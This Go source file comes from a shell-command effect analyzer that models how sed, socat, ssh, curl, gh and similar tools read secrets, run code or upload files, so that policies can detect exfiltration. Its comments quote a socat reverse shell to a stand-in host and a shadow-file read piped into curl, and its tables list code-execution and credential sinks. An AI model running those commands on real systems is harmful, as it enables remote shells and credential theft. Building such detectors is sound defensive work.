package bind

import (
	"regexp"
	"strings"

	"github.com/v0lka/flowsh/engine"
	"github.com/v0lka/flowsh/front/bash"
	"github.com/v0lka/flowsh/kb"
)

// ===========================================================================
// Binding corrections: command, option and value grammars
// ===========================================================================
//
// Each helper here pins one corrected binding behaviour and is wired into
// bindCommand / parseArgs / Bind at the choke point it concerns. The helpers
// are kept in one file so a future regression is traceable to the behaviour
// it reopens.

// ---------------------------------------------------------------------------
// netcat-dialect address grammar (socat EXEC:/SYSTEM:)
// ---------------------------------------------------------------------------

// execAddressPrefixes are the socat address types that RUN a program instead of
// naming a network destination. `socat EXEC:/bin/sh TCP:evil:4444` is a reverse
// shell, not an egress to a host called "EXEC"; the address component after the
// colon is the command line the client executes locally.
var execAddressPrefixes = []string{"exec:", "system:"}

// execAddress reports whether an address operand runs a command, and the command
// text when it does (`EXEC:/bin/sh`, `system:sh -c id`).
func execAddress(v string) (string, bool) {
	for _, p := range execAddressPrefixes {
		if len(v) > len(p) && strings.EqualFold(v[:len(p)], p) {
			return v[len(p):], true
		}
	}
	return "", false
}

// The connect address types a tunnelling client writes in front of its
// destination live in engine/hostshape.go's egressProtocols (tcp-connect:, …).

// ---------------------------------------------------------------------------
// GNU sed script sub-language
// ---------------------------------------------------------------------------

// sedScriptCommand is one effect-bearing command of a sed script.
type sedScriptCommand struct {
	kind engine.EffectKind
	// arg is the file (w/r) or the shell command (e). Empty for a command whose
	// argument the parse could not recover.
	arg string
}

// parseSedScript extracts the effect-bearing commands (w/W, r/R, e, s///e) of a
// GNU sed script. It never guesses: an argument it cannot recover is reported as
// unknown (empty arg → the binder widens the target to ⊤).
func parseSedScript(script string) []sedScriptCommand {
	var out []sedScriptCommand
	for _, piece := range splitSedCommands(script) {
		s := stripSedAddress(piece)
		if s == "" {
			continue
		}
		switch s[0] {
		case 'w', 'W':
			out = append(out, sedScriptCommand{kind: engine.KindFSWrite, arg: sedFilePath(s[1:])})
		case 'r', 'R':
			out = append(out, sedScriptCommand{kind: engine.KindFSRead, arg: sedFilePath(s[1:])})
		case 'e':
			out = append(out, sedScriptCommand{kind: engine.KindCodeExec, arg: strings.TrimSpace(s[1:])})
		case 's':
			if sedSubstExecutes(s) {
				out = append(out, sedScriptCommand{kind: engine.KindCodeExec})
			}
			// GNU sed's s command takes the same `w FILE` flag as the standalone
			// command: `s/re/repl/w FILE` truncates and rewrites FILE once a
			// substitution succeeded. Modelling only the standalone spelling let
			// a `FSWrite: Deny` policy admit an arbitrary-file truncation
			// (the fix text named s///w but only `w` was parsed).
			if target, ok := sedSubstWriteTarget(s); ok {
				out = append(out, sedScriptCommand{kind: engine.KindFSWrite, arg: target})
			}
		}
	}
	return out
}

// splitSedCommands splits a script at the command separators sed honours at the
// top level: ';' and newline, outside a /regex/ address and honouring the escape
// character. A `s///` or `y///` command carries its own delimiters, so the split
// keeps them intact.
func splitSedCommands(script string) []string {
	var (
		out   []string
		b     strings.Builder
		delim byte
		esc   bool
		inSub bool
		inAdr bool
		// atCmd is true while the piece holds only an address prefix (or
		// nothing): the position where a command letter is expected.
		atCmd = true
	)
	flush := func() {
		out = append(out, b.String())
		b.Reset()
		atCmd = true
	}
	for i := 0; i < len(script); i++ {
		c := script[i]
		switch {
		case esc:
			b.WriteByte(c)
			esc = false
		case c == '\\':
			b.WriteByte(c)
			esc = true
		case inSub:
			b.WriteByte(c)
			if c == delim {
				inSub = false
				atCmd = false
			}
		case inAdr:
			b.WriteByte(c)
			if c == delim {
				inAdr = false
			}
		case atCmd && (c == 's' || c == 'y') && i+1 < len(script) && isSedDelim(script[i+1]):
			// A substitution command: the delimiter is the next byte and every
			// separator until the closing delimiter belongs to the command.
			b.WriteByte(c)
			delim = script[i+1]
			inSub = true
			i++
			b.WriteByte(delim)
		case atCmd && c == '/':
			// A /regex/ address: its text may contain command letters.
			b.WriteByte(c)
			delim = '/'
			inAdr = true
		case c == ';' || c == '\n':
			flush()
		case c == '{' || c == '}':
			// A block brace is a command separator in sed's grammar: the
			// commands inside `{ … }` are parsed as if written on their own
			// lines, so flushing the brace lets a following `w`/`e`/`r` start
			// a new command piece.
			b.WriteByte(c)
			flush()
		default:
			b.WriteByte(c)
			if atCmd && !isSedAddrChar(c) {
				atCmd = false
			}
		}
	}
	flush()
	return out
}

// isSedAddrChar reports whether c can appear in a command address (a line
// number, a range, a step, a negation or the separating blanks).
func isSedAddrChar(c byte) bool {
	switch {
	case c >= '0' && c <= '9':
		return true
	}
	switch c {
	case '$', ',', '!', '~', '+', '-', ' ', '\t':
		return true
	}
	return false
}

// isSedDelim reports whether b can delimit an s/y command (any byte except
// backslash and newline).
func isSedDelim(b byte) bool { return b != '\\' && b != '\n' }

// sedFilePath recovers the file name of a w/W/r/R command: the rest of the
// command, with the leading blank separator removed and the file name taken up
// to an unescaped end-of-command marker.
func sedFilePath(rest string) string {
	rest = strings.TrimLeft(rest, " \t")
	if rest == "" {
		return ""
	}
	var b strings.Builder
	esc := false
	for i := 0; i < len(rest); i++ {
		c := rest[i]
		if esc {
			b.WriteByte(c)
			esc = false
			continue
		}
		if c == '\\' {
			esc = true
			continue
		}
		b.WriteByte(c)
	}
	return strings.TrimSpace(b.String())
}

// sedSubstExecutes reports whether an s/// command carries the `e` flag, which
// pipes the pattern space through a shell (GNU sed).
func sedSubstExecutes(s string) bool {
	flags, ok := sedSubstFlags(s)
	return ok && strings.ContainsRune(flags, 'e')
}

// sedSubstWriteTarget recovers the `w FILE` flag of an s/// command and returns
// the file it truncates once the substitution succeeds. ok reports that the flag
// is present; an empty target means the file name could not be recovered, which
// the binder widens to ⊤ rather than dropping the write.
func sedSubstWriteTarget(s string) (string, bool) {
	flags, ok := sedSubstFlags(s)
	if !ok {
		return "", false
	}
	j := strings.IndexByte(flags, 'w')
	if j < 0 {
		return "", false
	}
	return sedFilePath(flags[j+1:]), true
}

// sedSubstFlags returns the flag list of an s/// command — everything after the
// closing delimiter of the replacement (`s/re/repl/flags`, where FLAGS may be
// `g`, `p`, a number, `i`/`m`, `e` or `w FILE`).
func sedSubstFlags(s string) (string, bool) {
	if len(s) < 2 || !isSedDelim(s[1]) {
		return "", false
	}
	delim := s[1]
	n := 0
	esc := false
	for i := 2; i < len(s); i++ {
		c := s[i]
		if esc {
			esc = false
			continue
		}
		if c == '\\' {
			esc = true
			continue
		}
		if c == delim {
			n++
			if n == 2 {
				return s[i+1:], true
			}
		}
	}
	return "", false
}

// stripSedAddress removes a leading command address (`1`, `$`, `/re/`,
// `1,296`, `addr!`, `\%re%`) so the command letter is the first byte.
func stripSedAddress(s string) string {
	s = strings.TrimSpace(s)
	for {
		s = strings.TrimLeft(s, " \t")
		if s == "" {
			return s
		}
		switch {
		case s[0] >= '0' && s[0] <= '9', s[0] == '$':
			i := 0
			for i < len(s) && (s[i] >= '0' && s[i] <= '9' || s[i] == '$' || s[i] == '+' || s[i] == '~') {
				i++
			}
			s = s[i:]
		case s[0] == '/':
			i := strings.IndexByte(s[1:], '/')
			if i < 0 {
				return s
			}
			s = s[i+2:]
		case s[0] == '\\' && len(s) > 2:
			d := s[1]
			i := strings.IndexByte(s[2:], d)
			if i < 0 {
				return s
			}
			s = s[i+3:]
		case s[0] == '!':
			s = s[1:]
		case s[0] == ',':
			s = s[1:]
		default:
			return s
		}
	}
}

// ---------------------------------------------------------------------------
// ssh -o exec-bearing directives
// ---------------------------------------------------------------------------

// sshExecDirectives are the ssh_config directives whose value is a shell command
// line ssh runs locally (or, for RemoteCommand, on the server). `man ssh_config`
// documents ProxyCommand and LocalCommand as "executed with the user's shell".
// PKCS11Provider and SecurityKeyProvider name a shared object the client
// dlopen()s into its own process: attacker-chosen code runs with
// the client's privileges, so they are code-execution sinks exactly like
// ProxyCommand.
var sshExecDirectives = map[string]bool{
	"proxycommand":        true,
	"localcommand":        true,
	"knownhostscommand":   true,
	"permitlocalcommand":  true,
	"pkcs11provider":      true,
	"securitykeyprovider": true,
}

// sshCredDirectives are the ssh_config directives whose value names the
// client's own authentication material: the private key IdentityFile reads,
// the certificate CertificateFile reads, and the agent socket IdentityAgent
// connects to. `-o IdentityFile=KEY` is the documented equivalent of `-i KEY`
// (ssh_config(5)), so it is the credential access `-i` reports.
var sshCredDirectives = map[string]bool{
	"identityfile":    true,
	"certificatefile": true,
	"identityagent":   true,
}

// sshEnvDirectives are the ssh_config directives that forward the local
// environment to the server: SendEnv=NAME (sent when the server's AcceptEnv
// admits it) and SetEnv=NAME (without `=VALUE` the local value is sent). The
// variables named are read from the environment and leave with the connection
// .
var sshEnvDirectives = map[string]bool{
	"sendenv": true,
	"setenv":  true,
}

// splitSSHDirective splits an `-o` directive value into its lower-cased name
// and value. OpenSSH's own reader (misc.c WHITESPACE " \t\r\n", readconf.c
// strdelim) treats '=' and every whitespace character as the name/value
// delimiter, so `ProxyCommand<TAB>cmd`, `ProxyCommand\ncmd` and `ProxyCommand
// cmd` all carry the command; splitting on '=' and a single space only missed
// the tab/newline spellings.
func splitSSHDirective(v string) (name, val string) {
	v = strings.TrimSpace(v)
	if v == "" {
		return "", ""
	}
	if i := strings.IndexAny(v, "= \t\r\n"); i >= 0 {
		return strings.ToLower(strings.TrimSpace(v[:i])), strings.TrimSpace(v[i+1:])
	}
	return strings.ToLower(v), ""
}

// sshDirectiveExec reports the command line an `-o NAME=VALUE` directive runs.
// It accepts both the `NAME=VALUE` and the whitespace-joined `NAME VALUE`
// spellings. The boolean is false when the directive is not exec-bearing (or,
// for PermitLocalCommand, when the directive merely enables a command named
// elsewhere — it still denotes an exec-capable configuration, so it is treated
// as one).
func sshDirectiveExec(v string) (string, bool) {
	name, val := splitSSHDirective(v)
	if name == "" || !sshExecDirectives[name] {
		return "", false
	}
	// Every directive except PermitLocalCommand *is* a command line: an empty
	// value runs nothing. PermitLocalCommand only enables the LocalCommand
	// path, so it fires on a truthy value and names no subject of its own.
	if name == "permitlocalcommand" {
		switch strings.ToLower(val) {
		case "yes", "true", "on", "1":
			return "", true
		}
		return "", false
	}
	if val == "" {
		return "", false
	}
	return val, true
}

// sshDirectiveCred reports the credential target an `-o` directive names
// : the file (or agent socket) the client authenticates with.
// ssh_config's `none` disables the directive and names no file.
func sshDirectiveCred(v string) (string, bool) {
	name, val := splitSSHDirective(v)
	if name == "" || !sshCredDirectives[name] {
		return "", false
	}
	switch strings.ToLower(val) {
	case "", "none":
		return "", false
	}
	return val, true
}

// sshDirectiveEnv reports the environment variable names an `-o SendEnv=` /
// `-o SetEnv=` directive forwards to the server. A SetEnv
// spelling that carries its own `NAME=VALUE` sends a literal and reads
// nothing, so it names no variable; a pattern (`LC_*`) names a set the
// analysis cannot enumerate and is reported as the unknown name "".
func sshDirectiveEnv(v string) ([]string, bool) {
	name, val := splitSSHDirective(v)
	if name == "" || !sshEnvDirectives[name] || val == "" {
		return nil, false
	}
	if name == "setenv" && strings.Contains(val, "=") {
		return nil, false
	}
	var names []string
	for _, n := range strings.Fields(val) {
		if strings.ContainsAny(n, "*?[") {
			names = append(names, "")
			continue
		}
		names = append(names, strings.TrimPrefix(n, "$"))
	}
	return names, true
}

// ---------------------------------------------------------------------------
// a multi-character short option with an attached value
// ---------------------------------------------------------------------------

// attachedShortOption finds the longest declared single-dash option spec that
// prefixes token and is followed by ':' or '=' (Java's documented
// `-agentlib:<name>[=<opts>]` grammar and its general form). It returns the
// parameter and the attached value.
func attachedShortOption(cmd *kb.Command, token string) (kb.Param, string, bool) {
	if cmd == nil || len(token) < 4 || token[0] != '-' || token[1] == '-' {
		return kb.Param{}, "", false
	}
	bestLen := 0
	var best kb.Param
	for _, p := range cmd.Params {
		if p.Kind != kb.ParamOption || strings.HasPrefix(p.Spec, "--") {
			continue
		}
		// A one-letter option is already handled by the cluster splitter; this
		// path exists for the multi-letter specs the splitter cannot reach.
		if len(p.Spec) <= 2 || len(p.Spec) >= len(token) {
			continue
		}
		if !strings.HasPrefix(token, p.Spec) {
			continue
		}
		switch token[len(p.Spec)] {
		case ':', '=':
		default:
			continue
		}
		if len(p.Spec) > bestLen {
			bestLen, best = len(p.Spec), p
		}
	}
	if bestLen == 0 {
		return kb.Param{}, "", false
	}
	return best, token[bestLen+1:], true
}

// ---------------------------------------------------------------------------
// unique-prefix matching for long options
// ---------------------------------------------------------------------------

// longOptionPrefix resolves a `--name` miss against the command's declared long
// options by unique prefix (what getopt_long/argp do). It reports the matched
// parameter, and ambiguous when more than one declared option shares the prefix
// — the caller then degrades to ⊤ rather than picking one.
func longOptionPrefix(cmd *kb.Command, name string) (p kb.Param, found, ambiguous bool) {
	if cmd == nil || len(name) <= 2 || !strings.HasPrefix(name, "--") {
		return kb.Param{}, false, false
	}
	var hits []kb.Param
	for _, cand := range cmd.Params {
		if !strings.HasPrefix(cand.Spec, "--") {
			continue
		}
		if strings.HasPrefix(cand.Spec, name) {
			hits = append(hits, cand)
		}
	}
	switch len(hits) {
	case 0:
		return kb.Param{}, false, false
	case 1:
		return hits[0], true, false
	default:
		return kb.Param{}, false, true
	}
}

// ---------------------------------------------------------------------------
// curl's value grammars for a file reference
// ---------------------------------------------------------------------------

// nameAtFileSpecs are the options whose documented value grammar includes the
// `name@file` form (curl's --data-urlencode / --url-query).
var nameAtFileSpecs = map[string]bool{
	"--data-urlencode": true,
	"--url-query":      true,
}

// nameLtFileSpecs are the options whose documented value grammar includes the
// `name=<file` content form (curl's -F/--form).
var nameLtFileSpecs = map[string]bool{
	"-F": true, "--form": true,
}

// fileRefPathFor resolves a fileRef parameter's value to the file it reads. It
// understands every documented curl spelling — `@path`, `@-`, `name=@path`,
// `name@path` and `name=<path` — and returns the path so the caller's existing
// FSRead / taint / pairing logic applies unchanged.
//
// A value the analysis cannot see but whose provenance is already secret is a
// payload reference as well: the secret read that produced it is in the report
// (`set -- "$(cat /etc/shadow)"; curl -d "$1"`, `curl -d "$SECRET"`). Binding
// it as a destination widened the target to ⊤ and, through the ⊤
// escalation, added a CodeExec[⊤] that turned the documented exfiltration pair
// into a conservative report. The payload keeps its
// provenance on a bottom target — the value is data, not an address — and the
// egress pairs with the secret read exactly as the `@file` spelling does.
func fileRefPathFor(spec string, value Arg) (path string, fromStdin, ok bool) {
	if !value.Literal || value.Value == "" {
		if value.Taint.Contains(engine.TaintSecret) {
			return "", false, true
		}
		return "", false, false
	}
	return fileRefPathString(spec, value.Value)
}

// plainFileRefSpecs are options whose value is itself the path of a payload
// file when it is not written with the `@` convention: gh's --notes-file and
// --body-file name a file whose text is uploaded verbatim, and gh's -F is the
// documented alias of --notes-file in the release/issue subcommands (its
// `key=value` form belongs to `gh api`, where `key=@file` is the file
// spelling). The whole value is then the path, so the read is emitted exactly
// as for the `@file` form.
var plainFileRefSpecs = map[string]bool{
	"-F": true, "--notes-file": true, "--body-file": true, "--input": true,
}

func fileRefPathString(spec, v string) (path string, fromStdin, ok bool) {
	resolve := func(p string) (string, bool, bool) {
		switch p {
		case "-":
			return "", true, true
		case "":
			return "", false, false
		default:
			return p, false, true
		}
	}
	if strings.HasPrefix(v, "@") {
		return resolve(v[1:])
	}
	// name=@path
	if i := strings.IndexByte(v, '='); i >= 0 && i+1 < len(v) && v[i+1] == '@' {
		return resolve(v[i+2:])
	}
	// name=<path (curl's -F content-from-file form).
	if nameLtFileSpecs[spec] {
		if i := strings.Index(v, "=<"); i > 0 {
			p := v[i+2:]
			return resolve(p)
		}
	}
	// name@path (curl's --data-urlencode / --url-query form): the text before
	// the '@' is the field name, the rest names the file.
	if nameAtFileSpecs[spec] {
		if i := strings.IndexByte(v, '@'); i > 0 {
			name := v[:i]
			if !strings.ContainsAny(name, "=/\\") {
				return resolve(v[i+1:])
			}
		}
	}
	// A payload option whose value is the file itself when it is not written
	// with the `@` convention (gh --notes-file/--body-file/--input, and -F in
	// its release/issue meaning). A `key=value` field has no file to read and
	// keeps the `name=@path` handling above.
	if plainFileRefSpecs[spec] && !strings.ContainsAny(v, "=@") {
		return resolve(v)
	}
	return "", false, false
}

// ---------------------------------------------------------------------------
// a parameter whose value is a file of options
// ---------------------------------------------------------------------------

// optionFileSpecs names, per command, the parameters whose value is a *file of
// options*: the effects the invocation performs are written in that file, not on
// the command line. The analysis cannot read the file (no runtime I/O) and, for
// the stdin spellings, the text belongs to another command, so the invocation is
// degraded to ⊤ rather than reported as a bounded read of the file's path.
//
// `tar -T/--files-from` and `rsync --files-from` are list files (a selection of
// operands, not options) and are declared FSRead in the rows instead: the
// corpus' benign control pins that a list-file invocation must not raise ⊤.
var optionFileSpecs = map[string]map[string]bool{
	"curl":        {"-K": true, "--config": true},
	"ssh":         {"-F": true},
	"scp":         {"-F": true},
	"sftp":        {"-F": true},
	"autossh":     {"-F": true},
	"ssh-copy-id": {"-F": true},
}

// isOptionFile reports whether (command, spec) names a file of options.
func isOptionFile(cmd *kb.Command, spec string) bool {
	if cmd == nil {
		return false
	}
	return optionFileSpecs[cmd.Name][spec]
}

// ---------------------------------------------------------------------------
// a parameter whose value is a *script file* in the tool's own
// command language
// ---------------------------------------------------------------------------

// languageFileSpecs names, per command, the parameters whose value is a file
// holding the tool's own command language rather than data:
//
//   - psql's `-f`/`--file` runs a SQL script, and psql's command language
//     includes the `\!` meta-command and `\copy … from program`, each of which
//     runs a shell command. The row already declares the *inline* form of the
//     same capability (`-c`/`--command`) as CodeExec;
//   - sqlite3's `-init` runs the dot-command script of a file (`.shell`,
//     `.output`, `.read`), exactly the language that arrives on standard input
//     in frontend/bash's stdinCodeClients;
//   - gdb's `-x`/`--command` runs a debugger command file, whose `shell`
//     command is the same capability gdb's `-ex` carries inline;
//   - redis-cli's `--eval` runs a Lua script on the server: the script decides
//     which Redis commands execute, and `CONFIG SET dir` + `SAVE` writes an
//     arbitrary path while `SLAVEOF`/`REPLICAOF` ships the dataset to another
//     host — the same "the file decides the effects" shape as the three above,
//     and redis-cli is in frontend/bash's stdinCodeClients for it.
//
// The analysis cannot read the file (no runtime I/O), so the invocation's
// effect set is unknown: the result widens to ⊤ exactly as for a file of
// options and for a script delivered on standard input
// . The *inline* spellings keep their bounded treatment — their
// text is visible, so `psql -c 'select 1'` and `gdb -ex 'shell id'` stay
// bounded CodeExec.
var languageFileSpecs = map[string]map[string]bool{
	"psql":      {"-f": true, "--file": true},
	"sqlite3":   {"-init": true},
	"gdb":       {"-x": true, "--command": true},
	"redis-cli": {"--eval": true},
	// Deferred shell execution: at/batch `-f FILE` and crontab's
	// FILE positional install a file of commands the scheduler later runs
	// through /bin/sh, and `crontab -e` edits that file. The analysis cannot
	// read it, so the invocation widens to ⊤ exactly like the stdin spelling.
	"at":      {"-f": true, "--file": true},
	"batch":   {"-f": true, "--file": true},
	"crontab": {"FILE": true, "-e": true},
	// sftp's `-b FILE`/`--batch FILE` is a file of sftp commands — `put
	// SECRET`, and `!cmd` which runs a local shell command through system(3)
	// (sftp(1)). The analysis cannot read it, so the invocation widens to ⊤
	// exactly like the stdin spelling `-b -`, which the frontend already
	// degrades. The file's read is reported beside the ⊤.
	"sftp": {"-b": true, "--batch": true},
}

// isLanguageFile reports whether (command, spec) names a file of the command's
// own command language.
func isLanguageFile(cmd *kb.Command, spec string) bool {
	if cmd == nil {
		return false
	}
	return languageFileSpecs[cmd.Name][spec]
}

// ---------------------------------------------------------------------------
// history's / fc's optional FILENAME operand
// ---------------------------------------------------------------------------

// historyFileSpecs are the history-file options of bash's history and fc
// builtins. Each takes an optional FILENAME operand; without one bash uses
// HISTFILE, so the binder resolves that variable from the invocation's
// environment (historyDefaultFile) instead of reporting an unbound target.
var historyFileSpecs = map[string]map[string]bool{
	"history": {"-r": true, "-n": true, "-w": true, "-a": true},
	"fc":      {"-R": true, "-W": true, "-A": true},
}

// isHistoryFileSpec reports whether (command, spec) is one of the
// history-file options that receive an explicit FILENAME operand.
func isHistoryFileSpec(cmd *kb.Command, spec string) bool {
	if cmd == nil {
		return false
	}
	return historyFileSpecs[cmd.Name][spec]
}

// historyDefaultFile resolves HISTFILE from the invocation's environment
// assignments (the last assignment wins, as in the shell): a literal value
// names the file history writes or reads when no operand is given. A dynamic
// or absent HISTFILE reports false, and the effect stays ⊤.
func historyDefaultFile(cmd *kb.Command, env []EnvAssign) (string, bool) {
	if cmd == nil || (cmd.Name != "history" && cmd.Name != "fc") {
		return "", false
	}
	for i := len(env) - 1; i >= 0; i-- {
		if env[i].Name == "HISTFILE" && env[i].Value.Literal && env[i].Value.Value != "" {
			return env[i].Value.Value, true
		}
	}
	return "", false
}

// ---------------------------------------------------------------------------
// a *response file* (`@FILE`) supplies options, not an operand
// ---------------------------------------------------------------------------

// responseFileCommands are the commands whose argument grammar documents an
// `@FILE` word that is replaced, before the invocation runs, by the options
// that file contains: the GCC driver (gcc, and its cc/clang aliases — man gcc,
// "@file"), GNU ld, as, ar, strip and nm (man ld, "Read command-line options
// from file … The file may itself contain additional @file options"), and
// javac's `@argfile`.
//
// The content therefore decides the invocation's effects — `-wrapper` (run the
// compiler under an arbitrary program), `-fplugin=`/`--plugin` (load a shared
// object into the tool), `-specs=` and `-o` (relocate the output) are all
// options a response file can carry — and the analysis cannot read it, so the
// effect set is unknown and the result widens to ⊤. This is the option-file
// rule applied to the spelling the tool itself expands.
var responseFileCommands = map[string]bool{
	"gcc": true, "cc": true, "clang": true,
	"ld": true, "as": true, "ar": true, "strip": true, "nm": true,
	"objdump": true, "readelf": true, "strings": true,
	"javac": true,
}

// responseFileOperands returns, for a command that expands `@FILE` words, the
// operand describing the file each of them reads. The `@` is stripped so the
// read names the path the tool opens; a dynamic `@` operand (a response file
// whose own name is unknown) is returned with an empty literal value, which the
// read widens to ⊤.
func responseFileOperands(cmd *kb.Command, rest []Arg) ([]Arg, bool) {
	if cmd == nil || !responseFileCommands[cmd.Name] {
		return nil, false
	}
	var out []Arg
	for _, a := range rest {
		if !strings.HasPrefix(a.Value, "@") {
			continue
		}
		p := a
		if len(a.Value) > 1 {
			p.Value = a.Value[1:]
		} else if a.Literal {
			// A bare `@` operand names no file to expand.
			continue
		}
		out = append(out, p)
	}
	return out, len(out) > 0
}

// ---------------------------------------------------------------------------
// the local source operand of a remote-upload client
// ---------------------------------------------------------------------------

// uploadSourceIndices returns every operand index the invocation uploads.
//
// A code-host client takes more than one payload in one invocation
// (`gh release upload TAG FILE…`, `gh gist create FILE…`), and every one of
// them is read and shipped; reporting only the first would under-report the
// same way reporting none does. The subcommand operands are therefore matched
// as a documented phrase prefix, and every operand after it is a payload.
func uploadSourceIndices(cmd *kb.Command, ops []Arg) ([]int, bool) {
	if cmd == nil || len(ops) == 0 {
		return nil, false
	}
	word := func(i int) string {
		if i >= len(ops) || !ops[i].Literal {
			return ""
		}
		return ops[i].Value
	}
	// payloads returns the indices of the operands starting at first that name
	// a local file. `-` is standard input, not a path: its content is the
	// pipeline's, which the stdin taint already carries.
	payloads := func(first int) ([]int, bool) {
		var out []int
		for i := first; i < len(ops); i++ {
			if !ops[i].Literal || ops[i].Value == "" || ops[i].Value == "-" {
				continue
			}
			out = append(out, i)
		}
		return out, len(out) > 0
	}
	switch cmd.Name {
	case "aws":
		// aws s3 cp|mv|sync SRC DEST
		if word(0) == "s3" && (word(1) == "cp" || word(1) == "mv" || word(1) == "sync") && len(ops) > 2 {
			return []int{2}, true
		}
	case "gcloud":
		// gcloud storage cp|rsync|mv SRC DEST, gcloud compute scp SRC DEST
		if word(0) == "storage" && (word(1) == "cp" || word(1) == "rsync" || word(1) == "mv") && len(ops) > 2 {
			return []int{2}, true
		}
		if word(0) == "compute" && word(1) == "scp" && len(ops) > 2 {
			return []int{2}, true
		}
	case "rclone":
		// rclone copy|sync|copyto|move SRC DEST
		switch word(0) {
		case "copy", "sync", "copyto", "move":
			if len(ops) > 1 {
				return []int{1}, true
			}
		}
	case "kubectl":
		// kubectl cp SRC DEST
		if word(0) == "cp" && len(ops) > 1 {
			return []int{1}, true
		}
	case "svn":
		// svn import SRC URL
		if word(0) == "import" && len(ops) > 1 {
			return []int{1}, true
		}
	case "gh":
		// gh release upload|create TAG FILE…, gh gist create FILE…
		if word(0) == "release" && (word(1) == "upload" || word(1) == "create") {
			return payloads(3)
		}
		if word(0) == "gist" && word(1) == "create" {
			return payloads(2)
		}
	case "glab":
		// glab release create|upload TAG FILE…, glab snippet create FILE…
		if word(0) == "release" && (word(1) == "create" || word(1) == "upload") {
			return payloads(3)
		}
		if word(0) == "snippet" && word(1) == "create" {
			return payloads(2)
		}
	}
	return nil, false
}

// uploadSourceRead builds the FSRead of a local upload payload.
func uploadSourceRead(a Arg, atoms []engine.Atom) (engine.Effect, engine.Derivation) {
	var target engine.Scope
	switch {
	case a.Literal && a.Value != "":
		target = engine.ScopeOf(a.Value)
	case a.Dir != "":
		target = engine.ScopeOf(a.Dir)
	default:
		target = engine.ScopeTop()
	}
	taint := engine.TaintOf(engine.TaintFileSystem).Join(a.Taint)
	if a.Literal && engine.SecretPath(a.Value) {
		taint = taint.Join(engine.TaintOf(engine.TaintSecret))
	}
	e := engine.Effect{
		Kind:       engine.KindFSRead,
		Target:     target,
		Mode:       engine.ModeDirect,
		Certainty:  engine.CertaintyCertain,
		Taint:      taint,
		Reversible: true,
	}
	return e, derive(e, atoms, "fs.read")
}

// ---------------------------------------------------------------------------
// the whole-environment read spelling
// ---------------------------------------------------------------------------

// wholeEnvironmentDump reports whether the invocation prints the process
// environment, or the shell's whole variable set, rather than naming a
// variable. `printenv` with no operand prints every variable; `export` /
// `declare` / `typeset` / `readonly` print the variable (or function) set;
// bare `set` prints everything the shell holds.
//
// An invocation that names a variable or sets an option is not a dump: it is
// left to the row's own declaration (printenv VARIABLE → EnvRead{NAME},
// export NAME → EnvWrite{NAME}, set -e → option change).
func wholeEnvironmentDump(cmd *kb.Command, ops []Arg, matches []match) bool {
	if cmd == nil || len(ops) > 0 {
		return false
	}
	switch cmd.Name {
	case "printenv":
		// -0 only changes the record separator; the dump is still a dump.
		return true
	case "export", "declare", "typeset", "readonly":
		for _, m := range matches {
			switch m.param.Spec {
			case "-p", "-f":
				// printing forms: -p prints variables, -f functions
			default:
				return false
			}
		}
		return true
	case "set":
		// Any flag (`set -e`, `set -x`) changes shell options and prints
		// nothing; only the bare form dumps.
		return len(matches) == 0
	}
	return false
}

// wholeEnvironmentRead is the EnvRead a whole-environment dump performs. The
// target is ⊥ — no variable is named — and the effect is secret-tainted: the
// dump selects whatever credentials the process environment holds, which is the
// source the exfiltration pair needs. Without it the client contributed
// only its intrinsic ProcSpawn and an upload of the dump paired with nothing.
func wholeEnvironmentRead(cmd *kb.Command, ops []Arg, matches []match, cmdAtom engine.Atom) (engine.Effect, engine.Derivation, bool) {
	if !wholeEnvironmentDump(cmd, ops, matches) {
		return engine.Effect{}, engine.Derivation{}, false
	}
	e := engine.Effect{
		Kind:       engine.KindEnvRead,
		Target:     engine.ScopeBottom(),
		Mode:       engine.ModeDirect,
		Certainty:  engine.CertaintyCertain,
		Taint:      engine.TaintOf(engine.TaintSecret),
		Reversible: true,
	}
	return e, derive(e, []engine.Atom{cmdAtom}, ruleForKind(engine.KindEnvRead)), true
}

// ---------------------------------------------------------------------------
// a network subcommand's named remote survives the egress gate
// ---------------------------------------------------------------------------

// ---------------------------------------------------------------------------
// patch's targets come from the diff stream
// ---------------------------------------------------------------------------

// patchWritesHeader reports whether a `patch` invocation applies a diff (so it
// rewrites the files named in the diff's headers) rather than only reporting on
// it. --dry-run and --output-only write nothing.
func patchApplies(specs []string) bool {
	for _, s := range specs {
		switch s {
		case "--dry-run", "--output-only", "-o":
			return false
		}
	}
	return true
}

// topWrite is the conservative FSWrite over an unresolved target: the operation
// certainly writes, but which file it writes cannot be bound from the command
// line.
func topWrite() engine.Effect {
	return engine.Effect{
		Kind:       engine.KindFSWrite,
		Target:     engine.ScopeTop(),
		Mode:       engine.ModeDirect,
		Certainty:  engine.CertaintyCertain,
		Taint:      engine.TaintBottom(),
		Reversible: false,
	}
}

// isSedCommand reports whether cmd is GNU sed's row.
func isSedCommand(cmd *kb.Command) bool {
	return cmd != nil && (cmd.Name == "sed" || cmd.Name == "gsed")
}

// dropOptionFilledPositionals removes the positional parameters whose slot an
// option has already supplied. GNU sed takes its script from `-e SCRIPT` (or
// `-f FILE`), and the row's SCRIPT positional then has no operand: every
// operand of the invocation is an input file, which the FILE positional must
// see. Binding the first operand to SCRIPT instead described a path as script
// text and dropped its FSRead, so a credential upload through the
// `-e` spelling formed no exfiltration pair.
func dropOptionFilledPositionals(cmd *kb.Command, ps []kb.Param, matches []match) []kb.Param {
	if !isSedCommand(cmd) {
		return ps
	}
	filled := false
	for _, m := range matches {
		switch m.param.Spec {
		case "-e", "--expression", "-f", "--file":
			filled = true
		}
	}
	if !filled {
		return ps
	}
	out := make([]kb.Param, 0, len(ps))
	for _, p := range ps {
		if p.Spec == "SCRIPT" {
			continue
		}
		out = append(out, p)
	}
	return out
}

// isChmodCommand reports whether cmd is chmod's row.
func isChmodCommand(cmd *kb.Command) bool {
	return cmd != nil && cmd.Name == "chmod"
}

// isInstallCommand reports whether cmd is install's row.
func isInstallCommand(cmd *kb.Command) bool {
	return cmd != nil && cmd.Name == "install"
}

// isSevenZip reports whether cmd is one of the 7-Zip rows (7z, 7za).
func isSevenZip(cmd *kb.Command) bool {
	return cmd != nil && (cmd.Name == "7z" || cmd.Name == "7za")
}

// isPatchCommand reports whether cmd is patch's row.
func isPatchCommand(cmd *kb.Command) bool {
	return cmd != nil && cmd.Name == "patch"
}

// ---------------------------------------------------------------------------
// Shared helpers for the wiring in bind.go
// ---------------------------------------------------------------------------

// isOpenSSH reports whether cmd is an OpenSSH client row (-o directives).
func isOpenSSH(cmd *kb.Command) bool {
	return cmd != nil && cmd.Dialect == kb.DialectOpenSSH
}

